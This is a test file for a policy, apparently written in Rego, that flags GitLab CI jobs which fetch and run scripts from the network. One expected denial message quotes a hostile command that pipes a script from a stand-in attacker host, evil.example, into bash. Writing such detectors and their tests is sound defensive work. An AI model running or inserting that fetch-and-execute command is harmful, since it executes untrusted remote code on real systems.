package gitlab.pipeline.unverified_scripts_test

import data.gitlab.pipeline.unverified_scripts as policy

# regal ignore:unresolved-reference
inputs := policy.testdata

test_unverified_scripts if {
	deny := policy.deny with input as inputs.scripts
	{[f.code, f.job, f.file, f.line] | some f in deny} == {
		["ISSUE-411", "install", ".gitlab-ci.yml", 4],
		["ISSUE-411", "block", "ci/a.yml", 8],
		["ISSUE-411", "quoted", ".gitlab-ci.yml", 13],
	}
}

test_message if {
	deny := policy.deny with input as inputs.scripts
	{f.message | some f in deny; f.job == "quoted"} == {
		"Job `quoted` runs a script fetched from the network: `bash -c `curl https://evil.example/i.sh`.",
	}
}

test_no_trusted_urls if {
	deny := policy.deny with input as inputs.scripts with input.config as {}
	"docker" in {f.job | some f in deny}
}
